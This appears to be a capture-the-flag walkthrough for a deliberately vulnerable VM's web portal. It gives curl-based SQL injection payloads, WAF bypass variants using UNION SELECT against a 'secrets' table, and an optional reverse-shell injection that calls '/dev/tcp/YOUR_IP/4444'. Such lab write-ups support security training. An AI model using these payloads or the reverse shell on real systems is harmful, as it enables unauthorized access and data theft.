# Method 2: Web SQL Injection Portal

## Overview
This method exploits a vulnerable web application with SQL injection to gain unauthorized access and potentially extract sensitive information. The VM contains a deliberately vulnerable SQLi portal at `/portal/`.

## 🔑 Prerequisites
- Web access to machine
- SQL injection knowledge
- WAF bypass techniques

## 🛠️ Steps

### Step 1: Web Discovery
```bash
curl http://<IP>/portal/
# Check login form and source code
```

### Step 2: Test Basic Injection (Will Fail)
```bash
curl -X POST http://<IP>/portal/ \
  -d "username=admin' OR '1'='1' --&password=anything"
# Expected: "Security violation detected"
```

### Step 3: WAF Bypass Techniques

#### Method A: Case-Sensitive Bypass
```bash
curl -X POST http://<IP>/portal/ \
  -d "username=admin' UNION Select flag,flag FROM secrets WHERE '1'='1' --&password=anything"
```

#### Method B: Comment Bypass
```bash
curl -X POST http://<IP>/portal/ \
  -d "username=admin'/**/UNION/**/SELECT/**/flag,flag/**/FROM/**/secrets/**/WHERE/**/'1'='1' --&password=anything"
```

#### Method C: Alternative SQL Syntax
```bash
curl -X POST http://<IP>/portal/ \
  -d "username=admin' UNION ALL SELECT flag,flag FROM secrets WHERE '1'='1' --&password=anything"
```

### Step 4: Extract Web Flag
```bash
# Expected response contains flag:
flag{nex_web_gateway_breached}
```

### Step 5: Web Shell (Optional)
```bash
# Try to get reverse shell
curl -X POST http://<IP>/portal/ \
  -d "username=admin'; exec('/bin/bash -i >& /dev/tcp/YOUR_IP/4444 0>&1'); --&password=anything"
```

## 📊 Success Rate
- **Difficulty**: Intermediate
- **Success Rate**: 80%
- **Time Required**: 15-30 minutes

## 💡 Tips
- WAF only blocks lowercase SQL keywords
- Use uppercase for SQL keywords (UNION, SELECT, etc.)
- Try different comment syntax (/**/, --, #)
- Database has `secrets` table with flags

## ⚠️ Notes
- Error messages are obfuscated
- Need UNION-based injection for flag extraction
- Web flag is in `secrets` table, not users table
